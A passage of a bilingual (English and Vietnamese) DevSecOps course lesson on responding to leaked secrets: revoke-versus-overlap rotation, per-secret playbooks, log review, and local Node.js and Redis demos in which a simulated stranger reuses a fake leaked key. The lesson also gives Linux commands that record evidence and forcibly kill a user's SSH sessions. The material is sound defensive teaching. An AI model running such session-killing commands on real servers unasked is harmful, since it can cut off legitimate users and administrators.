  for (const [plus, text] of plan) console.log(&#96;  &#36;{at(plus)}  &#36;{text}&#96;);
}</code></pre>
<p>📄 <code>dso25/08-so-bi-mat.mjs</code></p>
<pre><code class="language-javascript">// Run three kich-ban.mjs commands and print exit codes
import { spawnSync } from 'node:child_process';
for (const args of [['check'], ['STORAGE_KEY', '11:10'], ['DEPLOY_SSH_KEY', '11:10']]) {
  const r = spawnSync('node', [&#96;&#36;{import.meta.dirname}/kich-ban.mjs&#96;, ...args], { encoding: 'utf8' });
  console.log(&#96;$ node kich-ban.mjs &#36;{args.join(' ')}&#96;);
  process.stdout.write(r.stdout + r.stderr);
  console.log(&#96;(mã thoát &#36;{r.status})&#92;n&#96;);
}</code></pre>
<pre><code class="language-bash">node dso25/08-so-bi-mat.mjs</code></pre>
<div class="out">$ node kich-ban.mjs check
STORAGE_KEY     đủ
REDIS_PASSWORD  đủ
JWT_SECRET      đủ
DEPLOY_SSH_KEY  đủ
SMTP_PASSWORD   THIẾU: owner, usage_log
1 bí mật chưa có kịch bản đủ
(mã thoát 1)

$ node kich-ban.mjs STORAGE_KEY 11:10
SỰ CỐ LỘ STORAGE_KEY: chủ backend-lead; thiệt hại có thể: đọc, ghi, xoá tệp người dùng
  11:10  báo chủ bí mật, mở kênh sự cố, bắt đầu ghi mốc giờ
  11:15  THU HỒI khoá cũ tại: trang quản lý khoá của nhà cung cấp kho tệp
  11:20  cấp khoá mới, nạp lại: backend
  11:30  thử: khoá cũ bị từ chối, ứng dụng chạy bằng khoá mới
  11:35  đọc: nhật ký truy cập của nhà cung cấp, lọc theo mã khoá
  11:55  kiểm tệp bị thêm, sửa, xoá trong cửa sổ lộ
  12:05  báo cáo ngắn: đã làm gì, còn chưa biết gì; hẹn việc dọn và quy tắc chặn
(mã thoát 0)

$ node kich-ban.mjs DEPLOY_SSH_KEY 11:10
SỰ CỐ LỘ DEPLOY_SSH_KEY: chủ devops; thiệt hại có thể: đăng nhập máy chủ với quyền của user deploy
  11:10  báo chủ bí mật, mở kênh sự cố, bắt đầu ghi mốc giờ
  11:15  cấp khoá mới, nạp vào: script deploy
  11:20  thử đăng nhập/gọi bằng khoá mới; ĐẠT mới đi tiếp
  11:30  THU HỒI khoá cũ tại: authorized_keys của user deploy trên máy chủ; rồi ghi bằng chứng (who, ss -tnp, log sshd), cắt phiên sshd của user deploy, chừa phiên quản trị của mình; thử: khoá cũ bị từ chối, ứng dụng chạy bằng khoá mới
  11:35  đọc: nhật ký sshd trên máy chủ
  11:55  tìm khoá lạ, cron lạ, tiến trình lạ
  12:05  báo cáo ngắn: đã làm gì, còn chưa biết gì; hẹn việc dọn và quy tắc chặn
(mã thoát 0)
</div>
<p>The first command reports four complete entries and <code>SMTP_PASSWORD</code> missing an owner and a log source, with exit code 1. The second prints the timeline for <code>STORAGE_KEY</code> (revoke first): report, revoke at minute 5, reissue and reload, test, read the log, check files, short report. The third is <code>DEPLOY_SSH_KEY</code> (overlap): add the new key at minute 5; at minute 10 <strong>log in with the new key and continue only if that passes</strong>; at minute 20 remove the old key, cut open sessions and confirm the old key is refused. If the minute-10 test fails, stop and fix it: the old key still works, so you are not locked out. The stranger still has access meanwhile, so watch the log. The minute marks are <strong>assumptions for practice</strong>, not an industry standard; your team sets deadlines by damage level. Run <code>check</code> in CI and a new secret without an owner turns it red.</p>

<h3>What if…</h3>
<ul>
<li><strong>The repo is private?</strong> Fewer readers, but still a leak: everyone with read access, every machine that cloned, every third-party integration. Still revoke.</li>
<li><strong>It was not pushed yet?</strong> The key is only on your machine: removing it from the commit is enough (<a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">lesson 2.4</a>), as long as you are sure it went nowhere else.</li>
<li><strong>It leaks at midnight and the owner does not answer?</strong> The playbook must name a backup person and who may revoke instead.</li>
<li><strong>It cannot be revoked (a key burned into an IoT device)?</strong> That is a design flaw. For now reduce its rights and block on the server side; long term give each device its own key so you can revoke one at a time.</li>
<li><strong>Someone messages "I found your key, pay me"?</strong> Revoke now, keep the message as evidence, pass it to the person in charge. Do not negotiate yourself.</li>
</ul>
<p><strong>Attacker's view:</strong> a key holder may use it to build their own doors: a new account, a new API key, a new line in <code>authorized_keys</code>. Revoking the leaked key is then not enough. That is why "what was newly created during the window?" always belongs in the log review.</p>

<h3>How companies do it</h3>
<ul>
<li>There is a written incident process and a reporting channel. In your first week ask: "If I see a leaked key, whom do I tell, and where?"</li>
<li>On outsourcing projects the key is often <strong>the client's</strong>. You do not change it yourself; you tell your lead, who informs the client within the deadline in the contract or security checklist.</li>
<li>Fewer long-lived keys: cloud login through OIDC (a temporary identity per run, see <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3</a>), short-lived keys, a secret manager that logs who read what.</li>
<li>Measure the time from leak to detection, and from detection to revocation. The two numbers tell you whether to invest in scanning or in process.</li>
<li>The incident ticket closes with: proof the old key is refused, the log conclusion (including what is unknown), and an owned prevention task. This is also evidence for client audits.</li>
<li>Drills: deliberately "leak" a test key and time how long revocation takes. The wider response process is in the <a href="/courses/incident-response">Incident Response course</a> (still being written; it will be covered there).</li>
</ul>

<h3>cuongthai.com today, and when one VPS plus scripts is still enough</h3>
<div class="note-ct"><p>cuongthai.com keeps secrets in an env file on the VPS and deploys with <code>deploy-nha.sh</code>. On 10 October 2026, running test/dev work on a personal machine with the real R2 key put test junk into the production bucket. That was not a key leak, but it shows the real key lives on more than one machine: in the secret register, "who holds it" must include dev machines.</p></div>
<p>One person running one VPS does not yet need incident software or a separate secret manager. Enough (a proposal, not a claim that it is done): a register without values, a script to change an env variable, the revocation page of each provider, and one drill rotating the R2 key at a quiet hour. Invest more when several people read secrets, there are several machines, or a client asks who read which key.</p>

<h3>Interviewers will ask</h3>
<p><strong>(Intern/fresher) "You pushed an API key to GitHub. What do you do, in order?"</strong> Model answer: tell the person in charge; revoke or rotate; check the old key is refused and the app runs on the new one; read logs from the push time; clean up if needed; add a blocking rule. <em>Follow-up:</em> why not delete the commit first? (Copies may already exist, and the key works while you clean.) <em>Common mistake:</em> starting with <code>git filter-repo</code> or "make the repo private".</p>
<p><strong>(1–2 years) "You changed the database password. Can the attacker still do anything?"</strong> Model answer: open sessions survive, record then cut them; check for newly created roles, functions and jobs; review logs for the window. <em>Follow-up:</em> how to rotate with little downtime? (Two login roles with the same rights, move gradually; after a leak cutting still comes first.) <em>Common mistake:</em> treating the password change as the end.</p>
<p><strong>(1–2 years) "How is a leaked <code>JWT_SECRET</code> different from a scheduled rotation?"</strong> Model answer: no grace period for the old key, since forged tokens signed with it would be accepted; force re-login, revoke refresh tokens, review privileged actions. <em>Follow-up:</em> why not tell real and fake tokens apart by looking? (Same key, equally valid signature.) <em>Common mistake:</em> "just wait for the tokens to expire".</p>
<p><strong>(3+ years) "Design leaked-secret handling for 20 repositories."</strong> Model answer: a register with owners and backups, playbooks by type, scanning and gates, central logs with enough retention, revocation deadlines by severity, drills, blameless reviews. <em>Follow-up:</em> what about revoking automatically on every scanner alert? (A false positive can take production down; automate low-risk or verified cases, give the rest a fast human approval.) <em>Common mistake:</em> listing tools without saying who decides.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>01-thu-tu.mjs</code> add scenario C: create the new key → revoke the old one → only then give the new key to the app. Write the table you <em>expect</em> first, then run.</li>
<li>In <code>05-nhat-ky.mjs</code> change the <code>--known</code> value to <code>203.0.113.10,198.51.100.77</code> and run. Explain how a wrong list of "known addresses" flips the conclusion. Restore it.</li>
<li>Fill in <code>owner</code> and <code>usage_log</code> for <code>SMTP_PASSWORD</code> and run <code>node dso25/kich-ban.mjs check</code>.</li>
<li>Write a register for your own project (at least 3 secrets, <strong>no values</strong>) and print a plan for one with <code>node dso25/kich-ban.mjs NAME 20:00</code>.</li>
</ol><p><strong>Done when:</strong> in step 1, after "revoke the old key" both app and stranger get <code>401</code> and the last step brings the app back to <code>200</code>; in step 2 the first conclusion changes to "no unknown source seen" (<code>không thấy nguồn lạ</code>); in step 3 the command reports <code>0 bí mật chưa có kịch bản đủ</code> (zero incomplete secrets); step 4 prints seven time marks for your secret.</p></div>
<p>This becomes part of the project milestone in the <a href="/courses/devsecops/learn?lessonSlug=dso-2-6-lab">chapter 2 lab</a>.</p>

<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">Revoke</span><span class="v">Make a key invalid where it was issued.</span></div><div class="kv"><span class="k">Rotate</span><span class="v">Replace with a new key and drop the old one.</span></div><div class="kv"><span class="k">Exposure window</span><span class="v">From leak to revocation.</span></div><div class="kv"><span class="k">Access / audit log</span><span class="v">A record of who did what, and when.</span></div><div class="kv"><span class="k">Fingerprint</span><span class="v">Part of a hash, to recognise a key without revealing it.</span></div><div class="kv"><span class="k">Playbook</span><span class="v">Steps written in advance for one kind of incident.</span></div><div class="kv"><span class="k">Blameless</span><span class="v">Reviewing to fix the system, not to punish people.</span></div></div>

<h3>📌 Summary</h3>
<ul>
<li>Report at once, then stop the old key from opening the door; history cleanup comes after.</li>
<li>Revoke-first versus overlap trades downtime against the time a stranger keeps access.</li>
<li>A password change does not cut open sessions; a leaked signing key gets no grace period.</li>
<li>Read logs from the moment of the leak, and absence of evidence is not evidence of safety.</li>
<li>Rewriting history does not recall copies in clones, forks, logs and caches.</li>
<li>Every incident leaves a tested block, a history rescan, and a complete line in the secret register.</li>
</ul>
<a class="link-card" href="https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Removing sensitive data</span><span class="lc-sub">Revoke first; where old commits survive a force push; when GitHub Support helps.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">OWASP — Secrets Management Cheat Sheet</span><span class="lc-sub">The secret lifecycle: revocation, rotation, logging and incident response.</span></span>
</a>
<a class="link-card" href="https://www.postgresql.org/docs/current/functions-admin.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐘</span>
  <span class="lc-body"><span class="lc-title">PostgreSQL — System Administration Functions</span><span class="lc-sub">What pg_terminate_backend does and who may call it.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/reference/cli/docker/compose/restart/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Docker Docs — docker compose restart</span><span class="lc-sub">Why restart does not apply new environment variables.</span></span>
</a>
<a class="link-card" href="https://www.microsoft.com/en-us/security/blog/2023/07/14/analysis-of-storm-0558-techniques-for-unauthorized-email-access/" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Microsoft — Analysis of Storm-0558</span><span class="lc-sub">How an acquired signing key was used to forge tokens.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Rule syntax, extend, entropy and allowlists.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.5 · Kịch bản khi bí mật đã lộ</span>
<h2>Khoá đã lộ thì việc đầu tiên là làm nó hết mở được cửa, dọn lịch sử là việc sau</h2>
<p class="lead">Ba bài trước tìm cách chặn và phát hiện. Bài này trả lời câu khó hơn: khoá <strong>đã</strong> ra ngoài rồi, ai làm gì trong giờ đầu? Học xong bạn chọn được thứ tự thay khoá theo từng loại bí mật, đọc được nhật ký để biết khoá đã bị dùng chưa, giải thích được vì sao viết lại lịch sử Git không đủ, và biến sự cố thành một quy tắc chặn mới.</p>

<h3>Phần đã học, và phần bài này đi tiếp</h3>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>, <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-5-xoay-bi-mat">Deploy VPS 4.5</a> và <a href="/courses/authentication/learn?lessonSlug=auth-11-2-xoay-khoa">Xác thực 11.2</a>: bí mật đã đẩy lên là đã lộ, xoay trước rồi mới dọn lịch sử bằng <code>git filter-repo</code>; khi xoay <em>định kỳ</em> có thể giữ khoá cũ thêm một lúc để không đá người dùng ra.</p></div>
<p>Ở đây không dạy lại lệnh dọn lịch sử. Ta làm phần còn thiếu: <strong>kịch bản theo từng loại bí mật</strong>, ai làm gì trong giờ đầu, và chỗ nào quy tắc "xoay định kỳ" trở thành <strong>sai</strong> khi khoá đã lộ.</p>
<p>Liên tưởng: bạn đăng nhầm ảnh chụp chìa khoá phòng trọ lên nhóm lớp. Xoá bài là nên làm, nhưng ai đã lưu ảnh vẫn đánh được chìa. Việc có tác dụng là <strong>thay ổ khoá</strong>. Sau đó mới hỏi: từ lúc đăng tới lúc thay, đã có ai vào phòng chưa?</p>
<div class="kv-grid"><div class="kv"><span class="k">Revoke (thu hồi)</span><span class="v">Làm khoá cũ hết hiệu lực tại nơi cấp. Đây là việc thay ổ khoá.</span></div><div class="kv"><span class="k">Rotate (xoay khoá)</span><span class="v">Cấp khoá mới, chuyển ứng dụng sang, thu hồi khoá cũ.</span></div><div class="kv"><span class="k">Exposure window (cửa sổ lộ)</span><span class="v">Khoảng từ lúc khoá ra ngoài tới lúc bị thu hồi. Không tính từ lúc bạn phát hiện.</span></div><div class="kv"><span class="k">Blast radius (bán kính thiệt hại)</span><span class="v">Cầm khoá đó thì làm được những gì.</span></div></div>

<h3>Thứ tự sáu việc, và ai làm trong giờ đầu</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Việc 1</span><span class="lz-t">Báo</span><span class="lz-d">Nói cho chủ bí mật ngay, kèm chỗ lộ và giờ. Không dán giá trị.</span></div><div class="lz-step"><span class="lz-k">Việc 2</span><span class="lz-t">Thu hồi / xoay</span><span class="lz-d">Cắt quyền của khoá cũ, kể cả phiên đang mở.</span></div><div class="lz-step"><span class="lz-k">Việc 3</span><span class="lz-t">Kiểm</span><span class="lz-d">Khoá cũ bị từ chối, ứng dụng chạy bằng khoá mới.</span></div><div class="lz-step"><span class="lz-k">Việc 4</span><span class="lz-t">Đọc nhật ký</span><span class="lz-d">Trong cửa sổ lộ, ai đã dùng, làm gì.</span></div><div class="lz-step"><span class="lz-k">Việc 5</span><span class="lz-t">Dọn bản sao</span><span class="lz-d">Mã, lịch sử Git, log, chat, ảnh Docker.</span></div><div class="lz-step"><span class="lz-k">Việc 6</span><span class="lz-t">Chặn tái diễn</span><span class="lz-d">Một quy tắc mới có ca thử, và sổ bí mật được sửa.</span></div></div>
<p>Các mục <strong>Demo 1…5</strong> bên dưới đánh số theo thứ tự chạy thử, không phải số việc; tiêu đề mỗi demo ghi nó thuộc việc nào trong sáu việc trên.</p>
<p>Một người có thể kiêm nhiều vai, nhưng mỗi việc phải có đúng một người nhận:</p>
<table><thead><tr><th>Vai</th><th>Việc trong giờ đầu</th><th>Intern có làm không?</th></tr></thead><tbody>
<tr><td>Người phát hiện</td><td>Báo ngay, giữ nguyên bằng chứng (đường dẫn, mã commit, giờ)</td><td>Có. Đây thường là bạn.</td></tr>
<tr><td>Chủ bí mật (secret owner)</td><td>Thu hồi, cấp mới, quyết định có chấp nhận gián đoạn không</td><td>Chỉ khi được giao rõ</td></tr>
<tr><td>Điều phối sự cố (incident lead)</td><td>Chia việc, quyết thứ tự, báo quản lý và khách hàng</td><td>Không</td></tr>
<tr><td>Người ghi chép (scribe)</td><td>Ghi mốc giờ: ai làm gì, thấy gì</td><td>Làm được, và là chỗ học tốt</td></tr>
</tbody></table>
<p>Tin nhắn báo nên đủ để người đọc hành động mà không phải hỏi lại:</p>
<pre><code class="language-text">[LỘ BÍ MẬT] STORAGE_KEY (kho tệp LabFlow)
Ở đâu : commit 4f2c9e1, tệp backup.sh, đã push lên origin/main
Lúc   : đẩy khoảng 10:00, tôi thấy lúc 11:08 (giờ VN, tức 03:00Z và 04:08Z)
Ai xem được: mọi người có quyền đọc repo, job CI
Tôi đã làm: chưa đổi gì
Cần: chủ khoá thu hồi. Không dán giá trị khoá vào kênh này.</code></pre>
<p>(Mã commit và giờ trong mẫu là ví dụ. <code>Z</code> nghĩa là giờ UTC; giờ Việt Nam là UTC+7, nên 10:00 giờ VN = 03:00Z.) Nếu bạn là người làm lộ, hãy nói đúng như vậy. Giấu thêm một giờ là thêm một giờ vào cửa sổ lộ.</p>

<h3>Chuẩn bị để chạy thử</h3>
<p>Cần Node 22 trở lên, git, gitleaks 8.30.1, shellcheck (bốn thứ này đã cài ở <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab 0.1</a>). Ngoài ra cần <code>redis-server</code> 6 trở lên (máy soạn dùng 8.2.2); lab 0.1 <strong>không</strong> cài Redis, xem lệnh cài ngay dưới. Tạo thư mục <code>dso25/</code>, chép các tệp dưới đây vào, cài thư viện đọc YAML rồi chạy lệnh <strong>từ thư mục cha</strong>:</p>
<pre><code class="language-bash"><span class="tok-comment"># macOS</span>
brew install redis
<span class="tok-comment"># Ubuntu hoặc WSL</span>
sudo apt update &amp;&amp; sudo apt install redis-server
<span class="tok-comment"># kiểm: phải in phiên bản v=6 trở lên</span>
redis-server --version</code></pre>
<pre><code class="language-bash">mkdir -p dso25 tmp/dso25
npm install js-yaml@4</code></pre>
<p>Máy soạn là macOS arm64, Node 26.8.1. Trên Windows hãy dùng WSL. Mọi khoá đều <strong>giả</strong>, sinh ngẫu nhiên lúc chạy. Máy chủ chỉ nghe ở <code>127.0.0.1</code> (cổng 20360, 20361, 20370).</p>
<p>📄 <code>dso25/nha-cung-cap.mjs</code> — một "nhà cung cấp kho tệp" tự viết. Nó cấp khoá, thu hồi khoá và ghi nhật ký. Đây là <strong>mô phỏng</strong>, không phải R2, S3 hay dịch vụ thật nào.</p>
<pre><code class="language-javascript">// "Nhà cung cấp kho tệp" TỰ VIẾT: cấp khoá, thu hồi khoá, ghi nhật ký truy cập.
import http from 'node:http';
import crypto from 'node:crypto';

export const fingerprint = (s) =&gt; crypto.createHash('sha256').update(s).digest('hex').slice(0, 12);

export async function startProvider(port) {
  const keys = new Map(); // khoá -&gt; { id, active }
  const log = [];
  let clock = Date.parse('2026-12-07T08:00:00Z'); // đồng hồ giả: kết quả chạy lại vẫn y nguyên
  const server = http.createServer((req, res) =&gt; {
    const found = keys.get(req.headers['x-api-key']);
    const status = found?.active ? 200 : 401;
    log.push({
      time: new Date(clock).toISOString(),
      keyId: found?.id ?? '-', // nhật ký ghi MÃ khoá, không bao giờ ghi giá trị
      ip: req.headers['x-demo-ip'] ?? req.socket.remoteAddress,
      agent: req.headers['user-agent'],
      method: req.method,
      path: req.url,
      status,
    });
    res.statusCode = status;
    res.setHeader('connection', 'close'); // mỗi lượt gọi một kết nối mới
    res.end();
  });
  await new Promise((ok) =&gt; server.listen(port, '127.0.0.1', ok));
  return {
    log,
    createKey(id) {
      const value = &#96;lfst_&#36;{crypto.randomBytes(18).toString('hex')}&#96;;
      keys.set(value, { id, active: true });
      return value;
    },
    revoke(value) { keys.get(value).active = false; },
    at(hhmm) { clock = Date.parse(&#96;2026-12-07T&#36;{hhmm}:00Z&#96;); },
    async call(key, { method = 'GET', path = '/files', ip = '203.0.113.10', agent = 'labflow-api/1.0' } = {}) {
      const r = await fetch(&#96;http://127.0.0.1:&#36;{port}&#36;{path}&#96;, {
        method,
        headers: { 'x-api-key': key, 'x-demo-ip': ip, 'user-agent': agent },
      });
      return r.status;
    },
    close() { server.closeAllConnections(); server.close(); },
  };
}</code></pre>

<h3>Demo 1 (việc 2): thu hồi trước, hay chồng hai khoá?</h3>
<p>📄 <code>dso25/01-thu-tu.mjs</code> — cùng một vụ lộ, thử hai thứ tự. Sau mỗi bước, ứng dụng và kẻ lạ cùng gọi một lần.</p>
<pre><code class="language-javascript">// Hai thứ tự thay khoá, đo trên cùng một nhà cung cấp tự viết.
import { startProvider } from './nha-cung-cap.mjs';

async function scenario(title, steps) {
  const p = await startProvider(20360);
  try {
    const world = { p, oldKey: p.createKey('key-A'), newKey: null };
    world.appKey = world.oldKey;
    console.log(&#96;&#92;n&#36;{title}&#96;);
    console.log('bước'.padEnd(34) + 'app'.padEnd(8) + 'kẻ lạ (cầm khoá cũ)');
    for (const [label, action] of [['(vừa phát hiện lộ)', () =&gt; {}], ...steps]) {
      action(world);
      const app = await p.call(world.appKey);
      const thief = await p.call(world.oldKey, { ip: '198.51.100.77', agent: 'curl/8.7.1' });
      console.log(label.padEnd(34) + String(app).padEnd(8) + thief);
    }
  } finally {
    p.close();
  }
}

const create = (w) =&gt; { w.newKey = w.p.createKey('key-B'); };
const deploy = (w) =&gt; { w.appKey = w.newKey; };
const revoke = (w) =&gt; { w.p.revoke(w.oldKey); };

await scenario('A. THU HỒI TRƯỚC (chặn ngay, app đứt một lúc)', [
  ['1. thu hồi khoá cũ', revoke],
  ['2. cấp khoá mới', create],
  ['3. đưa khoá mới vào app', deploy],
]);
await scenario('B. CHỒNG KHOÁ (app không đứt, kẻ lạ còn cửa)', [
  ['1. cấp khoá mới', create],
  ['2. đưa khoá mới vào app', deploy],
  ['3. thu hồi khoá cũ', revoke],
]);</code></pre>
<pre><code class="language-bash">node dso25/01-thu-tu.mjs</code></pre>
<div class="out">A. THU HỒI TRƯỚC (chặn ngay, app đứt một lúc)
bước                              app     kẻ lạ (cầm khoá cũ)
(vừa phát hiện lộ)                200     200
1. thu hồi khoá cũ                401     401
2. cấp khoá mới                   401     401
3. đưa khoá mới vào app           200     401

B. CHỒNG KHOÁ (app không đứt, kẻ lạ còn cửa)
bước                              app     kẻ lạ (cầm khoá cũ)
(vừa phát hiện lộ)                200     200
1. cấp khoá mới                   200     200
2. đưa khoá mới vào app           200     200
3. thu hồi khoá cũ                200     401</div>
<p>Đọc hai bảng: cách A chặn kẻ lạ ngay ở bước 1, đổi lại ứng dụng nhận <code>401</code> cho tới khi có khoá mới. Cách B không làm ứng dụng đứt, nhưng kẻ lạ còn <code>200</code> suốt hai bước. Không cách nào "đúng cho mọi trường hợp". Câu hỏi để chọn: <strong>thêm mười phút nữa khoá còn sống thì mất gì, so với mười phút ngừng dịch vụ?</strong></p>
<table><thead><tr><th>Tình huống</th><th>Chọn</th><th>Vì sao</th></tr></thead><tbody>
<tr><td>Khoá lộ công khai, quyền ghi hoặc xoá dữ liệu, hoặc tiêu tiền</td><td>Thu hồi trước</td><td>Gián đoạn sửa được; dữ liệu bị xoá hay bị lấy thì khó sửa</td></tr>
<tr><td>Nhà cung cấp cho tạo hai khoá, bạn đổi được trong vài phút, đang xem nhật ký trực tiếp</td><td>Chồng khoá, làm liền tay</td><td>Không gián đoạn, cửa sổ thêm rất ngắn và có người canh</td></tr>
<tr><td>Thu hồi trước thì tự khoá mình ra ngoài (khoá SSH duy nhất)</td><td>Thêm khoá mới, thử đăng nhập, rồi gỡ cũ</td><td>Mất đường vào máy chủ làm mọi việc sau đó bế tắc</td></tr>
</tbody></table>

<h3>Mỗi loại bí mật một kịch bản</h3>
<p>"Đổi mật khẩu" không phải một thao tác giống nhau. Hãy chuẩn bị sẵn bốn ô cho từng loại: thu hồi ở đâu, ai đang dùng nó, phải cắt thêm gì, đọc nhật ký nào.</p>
<table><thead><tr><th>Bí mật</th><th>Thu hồi ở đâu</th><th>Phải làm thêm (hay bị quên)</th></tr></thead><tbody>
<tr><td>Khoá API / khoá kho tệp của bên thứ ba</td><td>Trang quản lý khoá của nhà cung cấp</td><td>Kiểm tệp, hoá đơn, tài nguyên lạ tạo ra bằng khoá đó</td></tr>
<tr><td>Mật khẩu CSDL</td><td><code>ALTER ROLE</code> (PostgreSQL)</td><td>Cắt phiên đang mở; tìm role, bảng, hàm lạ</td></tr>
<tr><td>Mật khẩu Redis</td><td><code>ACL SETUSER</code> hoặc <code>requirepass</code></td><td>Gỡ hẳn mật khẩu cũ và <strong>lưu bền</strong> (xem Demo 2); cắt phiên đang mở; coi dữ liệu phiên đăng nhập là đã bị đọc</td></tr>
<tr><td>Khoá ký token (<code>JWT_SECRET</code>)</td><td>Vòng khoá của backend</td><td>Bỏ hẳn khoá cũ; mọi người đăng nhập lại; thu hồi cả refresh token</td></tr>
<tr><td>Khoá SSH deploy</td><td><code>authorized_keys</code> trên máy chủ</td><td>Ghi bằng chứng rồi <strong>cắt phiên đang mở</strong> (xem dưới bảng); tìm khoá lạ, cron lạ, dịch vụ lạ do người đã vào để lại</td></tr>
<tr><td>Token cá nhân của GitHub (PAT), token đọc/ghi kho ảnh</td><td>Developer settings của tài khoản cấp nó</td><td>Xem commit, gói, ảnh được đẩy lên bằng token đó</td></tr>
<tr><td><code>GITHUB_TOKEN</code> của một job</td><td>Tự hết hạn khi job kết thúc (theo tài liệu GitHub)</td><td>Job còn chạy thì huỷ job; vẫn phải xem nó đã làm gì</td></tr>
<tr><td>Bí mật webhook</td><td>Đổi ở cả bên gửi và bên nhận</td><td>Rà các sự kiện đã nhận trong cửa sổ lộ: có thể có sự kiện giả</td></tr>
</tbody></table>
<h4>Khoá SSH: gỡ dòng trong <code>authorized_keys</code> chưa đuổi được ai</h4>
<p><code>sshd</code> chỉ đọc <code>authorized_keys</code> lúc đăng nhập. Phiên đã mở vẫn sống sau khi bạn gỡ dòng, y như phiên Redis ở Demo 2. Thứ tự: thêm khoá mới và thử đạt → gỡ dòng khoá cũ (để không vào lại được) → ghi bằng chứng → cắt phiên → kiểm. Làm từ <strong>tài khoản quản trị khác user <code>deploy</code></strong>, và giữ phiên đó mở suốt lúc làm.</p>
<pre><code class="language-bash"><span class="tok-comment"># 1) ghi bằng chứng TRƯỚC khi cắt: ai đang vào, từ địa chỉ nào, log sshd</span>
who
sudo ss -tnp | grep sshd
sudo journalctl -u ssh -u sshd --since "2 days ago" &gt; sshd-evidence.log
<span class="tok-comment"># 2) nhận ra phiên của CHÍNH MÌNH để chừa lại</span>
echo "$SSH_CONNECTION"; tty; whoami
<span class="tok-comment"># 3) liệt kê tiến trình sshd đang chạy dưới user deploy, đọc kỹ</span>
pgrep -u deploy -af sshd
<span class="tok-comment"># 4) cắt các phiên đó</span>
sudo pkill -u deploy sshd
<span class="tok-comment"># 5) kiểm: còn gì đang chạy dưới user deploy?</span>
pgrep -u deploy -af .</code></pre>
<div class="callout danger"><p><strong>Chưa chạy trong bài (không có máy chủ Linux để thử):</strong> các lệnh trên viết cho Linux dùng OpenSSH. Đọc danh sách của <code>pgrep</code> trước khi <code>pkill</code>. Nếu chính bạn đang đăng nhập bằng user <code>deploy</code> thì lệnh này cắt luôn bạn: hãy vào bằng tài khoản quản trị khác trước, hoặc chỉ <code>sudo kill PID</code> từng phiên không phải của mình. Tên log và tiến trình khác nhau giữa các bản phân phối. <strong>Đạt khi:</strong> <code>pgrep -u deploy -af sshd</code> không còn dòng nào, đăng nhập bằng khoá cũ bị từ chối, và phiên quản trị của bạn vẫn sống. Kẻ lạ có thể đã để lại tiến trình chạy nền: lệnh cuối liệt kê mọi tiến trình còn lại của <code>deploy</code> để bạn soát.</p></div>
<p><strong>Webhook</strong> là lời gọi HTTP mà dịch vụ khác tự gửi tới bạn khi có sự kiện. Bí mật webhook dùng để kiểm lời gọi đó đúng là của họ.</p>

<h3>Demo 2 (việc 2): đổi mật khẩu chưa đá được người đang ở trong</h3>
<p>Nhiều người tưởng đổi mật khẩu là xong. Với kết nối giữ lâu, việc xác thực diễn ra <strong>một lần lúc đăng nhập</strong>. Giống bảo vệ chỉ kiểm thẻ ở cửa: đổi mẫu thẻ không đuổi được người đã vào. Ta thử trên Redis thật chạy tạm.</p>
<p>📄 <code>dso25/02-phien-cu.mjs</code></p>
<pre><code class="language-javascript">// Redis THẬT, chạy tạm trên 127.0.0.1: đổi mật khẩu có đá phiên đang mở ra không?
import net from 'node:net';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';

const PORT = 20370;
const pw = () =&gt; crypto.randomBytes(16).toString('hex');
const adminPw = pw(), oldPw = pw(), newPw = pw();

// Mật khẩu quản trị đi qua stdin, không nằm trên dòng lệnh
const server = spawn('redis-server', ['-'], { stdio: ['pipe', 'ignore', 'ignore'] });
server.stdin.end(&#96;port &#36;{PORT}&#92;nbind 127.0.0.1&#92;nsave ""&#92;nappendonly no&#92;nrequirepass &#36;{adminPw}&#92;n&#96;);

// Máy khách tối giản: giữ MỘT kết nối, gửi lệnh dạng dòng, đọc dòng trả lời
async function connect() {
  for (let i = 0; i &lt; 50; i++) {
    const sock = net.connect(PORT, '127.0.0.1');
    const ok = await new Promise((r) =&gt; sock.once('connect', () =&gt; r(true)).once('error', () =&gt; r(false)));
    if (!ok) { await new Promise((r) =&gt; setTimeout(r, 100)); continue; }
    sock.on('error', () =&gt; {});
    return {
      send(line) {
        if (sock.destroyed || sock.readableEnded) return Promise.resolve('(kết nối đã bị đóng)');
        return new Promise((resolve) =&gt; {
          const done = (v) =&gt; { sock.off('data', onData).off('close', onClose); resolve(v); };
          const onData = (d) =&gt; done(String(d).trim().split('&#92;r&#92;n')[0]);
          const onClose = () =&gt; done('(kết nối đã bị đóng)');
          sock.on('data', onData).on('close', onClose);
          sock.write(&#96;&#36;{line}&#92;r&#92;n&#96;);
        });
      },
      close: () =&gt; sock.destroy(),
    };
  }
  throw new Error('redis-server không lên');
}
const login = async (password) =&gt; {
  const c = await connect();
  const reply = await c.send(&#96;AUTH app &#36;{password}&#96;);
  c.close();
  return reply.startsWith('+OK') ? 'vào được' : 'bị từ chối (WRONGPASS)';
};

const opened = [];
try {
  const admin = await connect(); opened.push(admin);
